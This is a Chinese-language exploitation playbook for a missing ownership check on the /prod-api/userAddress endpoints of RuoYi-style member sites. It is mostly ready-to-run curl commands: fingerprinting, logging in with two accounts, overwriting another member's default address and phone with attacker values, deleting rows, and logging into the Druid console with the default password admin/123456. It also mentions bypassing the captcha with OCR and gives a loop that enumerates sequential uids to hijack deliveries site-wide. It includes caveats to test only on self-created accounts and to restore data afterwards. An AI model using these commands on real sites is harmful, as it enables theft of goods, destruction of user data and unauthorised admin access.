# RuoYi/若依风格会员站 /prod-api/userAddress 全域归属校验缺失（跨用户改写 + 跨用户删除，写侧 IDOR）

## 0. 适用面与指纹
- 目标类型：RuoYi/若依风格前后端分离会员站，业务接口统一挂 `/prod-api`。
- 指纹：`GET /prod-api/captchaImage` 回 `{"code":200,"img":"/9j/4AAQ...","uuid":"..."}`；`POST /prod-api/login` 回 `{"code":200,"msg":"操作成功","data":"<184B HS512 JWT>"}`（data 直接是裸 JWT，不带 Bearer 前缀）；用户名即手机号。
- 需要两个**自建**会员账号：A（验证者）、B（受害者对照）。缺一不可 —— 没有 B 的行就没有跨主体对照，单独改/删自己的行永远是假阳性。
- 可选但强烈建议：同站 Druid 监控台（`/prod-api/druid/`，常见默认口令）作为逐条 SQL 计数 oracle，把「服务端真的更新/删了一行」变成可计数证据。

## 1. 结构前提：user_address.id 恒等于会员 uid，且表无 user_id 列
这是本条能从「单点越权」升级为「可枚举批量」的根因，务必先确认：
```bash
curl -sk --noproxy '*' "$H/prod-api/user/detail" -H "Authorization: Bearer $TA"   # → data.id = A 的 uid
curl -sk --noproxy '*' "$H/prod-api/userAddress/list" -H "Authorization: Bearer $TA"   # → data[].id 与 uid 相同
```
实测：A `user/detail.id = 61207` 对应其地址行 `id = 61207`；B `61264` 对应 `61264`。
Druid sql.json 佐证：
- sql-71：`update user_address SET phone=?,name=?,province=?,city=?,region=?,province_city_region=?,address=?,is_default=? where id=?` —— WHERE 只有 id
- sql-93：`DELETE FROM user_address WHERE (id = ?)`
- sql-67：`INSERT INTO user_address (id,phone,name,province,city,region,province_city_region,address,is_default,create_time)` —— **列清单里没有 user_id**
⇒ 表结构上不存在归属列，任何自增整数 uid 就是潜在主键，可顺序枚举。

## 2. 取两个会员会话
```bash
H='https://<HOST>'
curl -sk --noproxy '*' -X POST "$H/prod-api/login" -H 'Content-Type: application/json' \
  -d '{"phone":"<A手机>","password":"<A口令>"}'    # → {"code":200,"msg":"操作成功","data":"<JWT>"}
curl -sk --noproxy '*' -X POST "$H/prod-api/login" -H 'Content-Type: application/json' \
  -d '{"phone":"<B手机>","password":"<B口令>"}'
# B 若无号：POST /prod-api/register（captchaImage 4 位图形码可 OCR 过），注册成功即可登录
```

## 3. 归属基线（关键对照，证明读侧隔离本来正常）
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TB" "$H/prod-api/userAddress/list"
# → {"code":200,"data":[{"id":61264,"phone":"<B>","name":"B_REST","address":"ADDR_B_REST","isDefault":0}]}
curl -sk --noproxy '*' -H "Authorization: Bearer $TA" "$H/prod-api/userAddress/list"
# → data 中只有自己的行（如 id=61207），不含 B 的行
```
（若 B 还没有地址行：`POST /prod-api/userAddress/add`，接口**不回 id**，需从 list 里取。字段：phone/name/province/city/region/provinceCityRegion/address/isDefault。）

## 4. 核心一：PUT /prod-api/userAddress/edit 跨用户改写
A 用**自己**的 JWT，body.id 指向 B 的行：
```bash
curl -sk --noproxy '*' -X PUT "$H/prod-api/userAddress/edit" \
  -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
  -d '{"id":61264,"phone":"<A手机>","name":"V_PWN","province":"1","city":"1","region":"1",
       "provinceCityRegion":"北京市北京市朝阳区","address":"ATTACKER_ADDR","isDefault":1}'
# → HTTP 200 {"code":200,"msg":"操作成功","data":null}
```
受害者侧回读（用自己的 token）：
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TB" "$H/prod-api/userAddress/list"
# → [{"id":61264,"phone":"<A手机>","name":"V_PWN","address":"ATTACKER_ADDR","isDefault":1,...}]
```
要点：**isDefault=1 + 把 phone 换成攻击者号码**是危害的关键 —— 受害者下单默认走该地址，商品寄到攻击者处且平台联系不上受害者（实物配送劫持）。
payload 坑：`name` 超过 10 字符会 500 系统异常（Druid LastError = `MysqlDataTruncation: Data too long for column 'name'`），这是列长限制不是权限修复；缩短到 ≤10 字符后稳定 200。

## 5. 核心二：DELETE /prod-api/userAddress/{id} 跨用户删除
```bash
curl -sk --noproxy '*' -X DELETE "$H/prod-api/userAddress/61264" -H "Authorization: Bearer $TA"
# → HTTP 200 {"code":200,"msg":"操作成功","data":null}
curl -sk --noproxy '*' -H "Authorization: Bearer $TB" "$H/prod-api/userAddress/list"
# → {"code":200,"msg":"操作成功","data":[]}
```

## 6. 阴性对照（必做，排除假阳性）
```bash
curl -sk --noproxy '*' -X DELETE "$H/prod-api/userAddress/99999999" -H "Authorization: Bearer $TA"
# → HTTP 200 {"code":500,"msg":"操作失败","data":null}
curl -sk --noproxy '*' -X PUT "$H/prod-api/userAddress/edit" -H "Authorization: Bearer $TA" \
  -H 'Content-Type: application/json' -d '{...自己的 id...}'      # → 200，证明 handler 本身正常
```

## 7. Druid SQL 计数硬证据（可选，强烈建议）
```bash
curl -sk --noproxy '*' -c druid.jar -X POST "$H/prod-api/druid/submitLogin" \
  --data-urlencode 'loginUsername=admin' --data-urlencode 'loginPassword=123456'
curl -sk --noproxy '*' -b druid.jar "$H/prod-api/druid/sql.json" -o sql.json
curl -sk --noproxy '*' -b druid.jar "$H/prod-api/druid/sql-93.json"   # DELETE 条目
curl -sk --noproxy '*' -b druid.jar "$H/prod-api/druid/sql-71.json"   # UPDATE 条目
```
期望：命中后 `ExecuteCount +1` 且 `EffectedRowCount +1`；不存在 id 的对照请求只 `ExecuteCount +1`、EffectedRowCount 不动。
（登记时 Druid 口令已改为非默认者，此 oracle 失效，改用受害者侧 list 回读做判据。）

## 8. 批量面（仅在自建 uid 段内小范围验证，严禁对真实用户批量执行）
```bash
BASE="$H/prod-api"
for uid in $(seq 61201 61300); do
  curl -sk --noproxy '*' -X PUT "$BASE/userAddress/edit" -H "Authorization: Bearer $TA" \
    -H 'Content-Type: application/json' \
    -d "{\"id\":$uid,\"phone\":\"<A手机>\",\"name\":\"PWN\",\"province\":\"1\",\"city\":\"1\",\"region\":\"1\",\"provinceCityRegion\":\"北京市北京市朝阳区\",\"address\":\"ATTACKER_ADDR\",\"isDefault\":1}"
done
```
返回 `操作成功` 即命中该会员已存在的地址行；`操作失败` 表示该 uid 无地址行。
⚠️ 这是破坏性写操作：只对自建账号验证，不遍历真实用户（配送劫持会造成实际财产损失）。

## 9. 判据汇总
| 观测 | 结论 |
|---|---|
| A 的 PUT/DELETE 打 B 的 id 回 code:200 **且** B 侧回读被改/清空 **且** Druid EffectedRowCount +1 | 缺归属校验成立（本条） |
| 回 code:200 但 B 侧无变化 / 计数不动 | 假阳性：可能是逻辑删除标记、命中别的表，或前端假象 |
| 回 `code:500 操作失败` 且计数不动 | 已修复（WHERE 加了 user_id 条件） |
| 任何 id（含 99999999）都回 code:200 | 老实现未做存在性校验，需重新标定判据 |

## 10. 失败常见原因
1. **走了代理**：TLS 断链 → 全 000，误判接口不存在。必须 `--noproxy '*'`。
2. **只用一个账号**：改/删自己刚建的行必然成功，是假阳性；必须先做「A 的 list 看不到 B 的行」的归属基线。
3. **JWT 串号**：A/B 两个 token 混用，最易把「自己的行」当越权。发送前打印 token 前 20 字符核对。
4. **id 取错**：`/userAddress/add` 不回 id，必须从对应账号的 list 里取；跨账号 list 得到空集。
5. **name 超长**：>10 字符 → 500 `Data too long for column 'name'`，会被误读成"被拦截"。
6. **id 传成行主键以外的东西**：本表 id 就是 uid，别拿地址行的其他字段当索引。

## 11. 已知边界（实测排除项，别再耗时间）
- `PUT /userAddress/edit` 追加 `"userId":61207` **无效**（A 侧 list 仍不含该行）→ 无法用参数注入改归属。
- `GET /userAddress/{id}` → `Request method 'GET' not supported`（handler 只有 DELETE）；`OPTIONS` 回 `Allow: DELETE,OPTIONS`。
- `POST /userAddress/query|select|page|getInfo` 均方法不支持。
- `DELETE /userAddress/export|download`、`/finance/download` 恒定返回 60B「请求参数有误，请联系管理员」，未取到导出数据。
⇒ **本漏洞上限为跨用户写 + 删，不含跨用户读**；要拿 PII 需另找 `/userAddress/list` 的分页/导出缺陷。

## 12. 危害
1. **配送劫持（实物损失）**：改 isDefault + 手机号 → 商品寄到攻击者处、客服联系不上受害者。
2. **可用性破坏**：删掉地址行 → 受害者无法下单/收货。
3. **批量性**：uid 自增（实测相邻会员 61207/61264），一条循环即可遍历全站会员。
4. **隐蔽性**：受害者侧无通知，只有主动查看地址列表才会发现。
> 定级 high（业务破坏 + 可批量 + 可致实物损失；不含数据读取）。

## 13. 复原与合规
- 验证后务必用 B 的 token `POST /userAddress/add` 重建被删/被改的行，勿遗留脏数据。
- 如被改的 isDefault 指向了攻击者地址，先改回再删本条测试行。